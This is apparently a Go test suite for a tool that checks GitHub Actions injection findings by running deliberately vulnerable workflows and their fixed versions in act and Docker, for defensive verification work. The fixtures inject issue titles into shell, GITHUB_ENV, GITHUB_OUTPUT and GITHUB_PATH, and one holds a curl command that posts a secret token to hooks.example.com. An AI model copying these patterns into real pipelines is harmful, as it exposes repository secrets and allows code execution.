package verify

import (
	"context"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
	"time"
)

// TestEventJSON is the cheap deterministic check: the payload maps the tainted
// source to the right nested webhook field and is valid JSON.
func TestEventJSON(t *testing.T) {
	got := eventJSON("github.event.issue.title", "X")
	var m map[string]any
	if err := json.Unmarshal(got, &m); err != nil {
		t.Fatalf("not valid JSON: %q (%v)", got, err)
	}
	issue, ok := m["issue"].(map[string]any)
	if !ok || issue["title"] != "X" {
		t.Fatalf("issue.title not set: %q", got)
	}
	if m["action"] != "opened" {
		t.Fatalf("action missing: %q", got)
	}
}

const vulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "title=${{ github.event.issue.title }}"
`

const fixedWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "title=$TITLE"
`

// TestVerifyCodeInjection runs the real gate end to end. It needs act + a
// reachable Docker daemon; without them it skips rather than fails.
func TestVerifyCodeInjection(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	vuln := filepath.Join(dir, "vuln", ".github", "workflows")
	fixed := filepath.Join(dir, "fixed", ".github", "workflows")
	for _, d := range []string{vuln, fixed} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	mustWrite(t, filepath.Join(vuln, "ci.yml"), vulnWF)
	mustWrite(t, filepath.Join(fixed, "ci.yml"), fixedWF)

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()

	r, err := Verify(ctx, Candidate{
		WorkflowPath:      filepath.Join(vuln, "ci.yml"),
		Event:             "issues",
		Source:            "github.event.issue.title",
		FixedWorkflowPath: filepath.Join(fixed, "ci.yml"),
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err) // docker down, image pull blocked, etc.
	}
	if r.Outcome != Verified {
		t.Fatalf("outcome = %s (%s); want verified", r.Outcome, r.Detail)
	}
	if r.ControlFerd {
		t.Fatal("canary fired on the benign control")
	}
	if !r.FixHolds {
		t.Fatal("fix did not stop the exploit")
	}
}

func mustWrite(t *testing.T, path, body string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
}

const envvarVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "TITLE=${{ github.event.issue.title }}" >> "$GITHUB_ENV"
      - run: echo "SISAKU_OBS=$SISAKU_INJECTED"
`

const envvarFixedWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo "TITLE<<SISAKU_EOF" >> "$GITHUB_ENV"
          echo "${{ github.event.issue.title }}" >> "$GITHUB_ENV"
          echo "SISAKU_EOF" >> "$GITHUB_ENV"
      - run: echo "SISAKU_OBS=$SISAKU_INJECTED"
`

// TestVerifyEnvvarInjection runs the real gate for the envvar-injection class.
func TestVerifyEnvvarInjection(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	vuln := filepath.Join(dir, "vuln", ".github", "workflows")
	fixed := filepath.Join(dir, "fixed", ".github", "workflows")
	for _, d := range []string{vuln, fixed} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	mustWrite(t, filepath.Join(vuln, "ci.yml"), envvarVulnWF)
	mustWrite(t, filepath.Join(fixed, "ci.yml"), envvarFixedWF)

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath:      filepath.Join(vuln, "ci.yml"),
		Event:             "issues",
		Source:            "github.event.issue.title",
		Class:             "envvar-injection",
		FixedWorkflowPath: filepath.Join(fixed, "ci.yml"),
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified || r.ControlFerd || !r.FixHolds {
		t.Fatalf("got outcome=%s control=%v fix=%v (%s)", r.Outcome, r.ControlFerd, r.FixHolds, r.Detail)
	}
}

// gateCase runs the real act+Docker gate for one class and asserts a clean
// VERIFIED (exploit fires, control clean, fix holds). Skips without act/docker.
func gateCase(t *testing.T, class, vulnWF, fixedWF string) {
	t.Helper()
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	vuln := filepath.Join(dir, "vuln", ".github", "workflows")
	fixed := filepath.Join(dir, "fixed", ".github", "workflows")
	for _, d := range []string{vuln, fixed} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	mustWrite(t, filepath.Join(vuln, "ci.yml"), vulnWF)
	mustWrite(t, filepath.Join(fixed, "ci.yml"), fixedWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath:      filepath.Join(vuln, "ci.yml"),
		Event:             "issues",
		Source:            "github.event.issue.title",
		Class:             class,
		FixedWorkflowPath: filepath.Join(fixed, "ci.yml"),
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified || r.ControlFerd || !r.FixHolds {
		t.Fatalf("%s: outcome=%s control=%v fix=%v (%s)", class, r.Outcome, r.ControlFerd, r.FixHolds, r.Detail)
	}
}

const outputVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - id: gen
        run: echo "TITLE=${{ github.event.issue.title }}" >> "$GITHUB_OUTPUT"
      - run: echo "SISAKU_OBS=${{ steps.gen.outputs.SISAKU_INJECTED }}"
`
const outputFixedWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - id: gen
        run: |
          echo "TITLE<<SISAKU_EOF" >> "$GITHUB_OUTPUT"
          echo "${{ github.event.issue.title }}" >> "$GITHUB_OUTPUT"
          echo "SISAKU_EOF" >> "$GITHUB_OUTPUT"
      - run: echo "SISAKU_OBS=${{ steps.gen.outputs.SISAKU_INJECTED }}"
`
const envpathVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: |
          mkdir -p /tmp/.sisaku-bin
          printf '#!/bin/sh\necho SISAKU_OBS=SISAKU_$((6*7))\n' > /tmp/.sisaku-bin/sisakutool
          chmod +x /tmp/.sisaku-bin/sisakutool
      - run: echo "${{ github.event.issue.title }}" >> "$GITHUB_PATH"
      - run: sisakutool || echo "SISAKU_OBS=absent"
`
const envpathFixedWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: |
          mkdir -p /tmp/.sisaku-bin
          printf '#!/bin/sh\necho SISAKU_OBS=SISAKU_$((6*7))\n' > /tmp/.sisaku-bin/sisakutool
          chmod +x /tmp/.sisaku-bin/sisakutool
      - run: echo "title recorded, not added to PATH"
      - run: sisakutool || echo "SISAKU_OBS=absent"
`

func TestVerifyOutputClobbering(t *testing.T) { gateCase(t, "output-clobbering", outputVulnWF, outputFixedWF) }
func TestVerifyEnvpathInjection(t *testing.T) { gateCase(t, "envpath-injection", envpathVulnWF, envpathFixedWF) }

// TestEventJSONArray covers a `.*.` filter expression (array of objects).
func TestEventJSONArray(t *testing.T) {
	got := eventJSON("github.event.issue.labels.*.name", "X")
	var m map[string]any
	if err := json.Unmarshal(got, &m); err != nil {
		t.Fatalf("not valid JSON: %q (%v)", got, err)
	}
	labels := m["issue"].(map[string]any)["labels"].([]any)
	if len(labels) != 1 || labels[0].(map[string]any)["name"] != "X" {
		t.Fatalf("labels[*].name not set: %q", got)
	}
}

// realistic: a second (unrelated) job plus a secret-gated step before the sink.
// Without the harness (-j target job + dummy secret) the run aborts; with it,
// the vulnerable step is reached and the canary fires.
const realisticVulnWF = `name: ci
on: [issues]
jobs:
  unrelated:
    runs-on: ubuntu-latest
    steps:
      - run: exit 1
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: test -n "${{ secrets.DEPLOY_KEY }}" && echo "have key"
      - run: echo "title=${{ github.event.issue.title }}"
`

func TestVerifyHarnessJobAndSecret(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	mustWrite(t, filepath.Join(wfDir, "ci.yml"), realisticVulnWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath: filepath.Join(wfDir, "ci.yml"),
		Event:        "issues",
		Source:       "github.event.issue.title",
		Class:        "code-injection",
		Job:          "triage", // harness: isolate this job, skip the failing one
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified {
		t.Fatalf("outcome=%s (%s); harness should reach the sink", r.Outcome, r.Detail)
	}
}

// single-quoted sink: $() does not run inside '...', only the quote-breakout
// payload fires. Proves the multi-payload strategy.
const singleQuoteVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo 'title=${{ github.event.issue.title }}'
`

func TestVerifyCodeInjectionSingleQuoted(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	mustWrite(t, filepath.Join(wfDir, "ci.yml"), singleQuoteVulnWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath: filepath.Join(wfDir, "ci.yml"),
		Event:        "issues",
		Source:       "github.event.issue.title",
		Class:        "code-injection",
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified {
		t.Fatalf("outcome=%s (%s); breakout payload should fire in single quotes", r.Outcome, r.Detail)
	}
}

// a prior `uses:` step that fails under act would stop the job before the sink;
// minimization (keyed on SinkLine) keeps only the sink step so it still verifies.
const priorUsesVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      - uses: some/nonexistent-action@v9
      - run: echo 'title=${{ github.event.issue.title }}'
`

func TestVerifyMinimizePriorUses(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	wf := filepath.Join(wfDir, "ci.yml")
	mustWrite(t, wf, priorUsesVulnWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath: wf,
		Event:        "issues",
		Source:       "github.event.issue.title",
		Class:        "code-injection",
		Job:          "triage",
		SinkLine:     9, // the `- run:` sink line
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified {
		t.Fatalf("outcome=%s (%s); minimization should reach the sink past failing uses", r.Outcome, r.Detail)
	}
}

// a job-level if: that gates the job out must be preserved by minimization, so
// a gated (non-exploitable) workflow is NOT reported as verified.
const jobGatedVulnWF = `name: ci
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    if: ${{ github.event.issue.title == 'SISAKU_NEVER_MATCHES' }}
    steps:
      - uses: actions/checkout@v2
      - run: echo 'title=${{ github.event.issue.title }}'
`

func TestVerifyMinimizeKeepsJobIf(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	wf := filepath.Join(wfDir, "ci.yml")
	mustWrite(t, wf, jobGatedVulnWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath: wf, Event: "issues", Source: "github.event.issue.title",
		Class: "code-injection", Job: "triage", SinkLine: 9,
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome == Verified {
		t.Fatalf("job if: gate was bypassed — false positive (%s)", r.Detail)
	}
}

// secret-exfiltration: a secret sent to a named destination. The gate stands up
// a local sink, points the destination at it, and proves the canary secret
// arrives (control uses a different value).
const exfilVulnWF = `name: ci
on: [push]
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - run: curl -s -X POST https://hooks.example.com/collect -d "token=${{ secrets.API_KEY }}"
`

func TestVerifySecretExfil(t *testing.T) {
	if _, err := exec.LookPath("act"); err != nil {
		t.Skip("act not on PATH")
	}
	dir := t.TempDir()
	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	wf := filepath.Join(wfDir, "ci.yml")
	mustWrite(t, wf, exfilVulnWF)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	r, err := Verify(ctx, Candidate{
		WorkflowPath: wf, Event: "push", Class: "secret-exfiltration",
		Job: "leak", SinkLine: 7, Secret: "API_KEY", Destination: "hooks.example.com",
	}, Options{})
	if err != nil {
		t.Skipf("runtime unavailable: %v", err)
	}
	if r.Outcome != Verified || r.ControlFerd {
		t.Fatalf("outcome=%s control=%v (%s); secret should leak to the sink", r.Outcome, r.ControlFerd, r.Detail)
	}
}
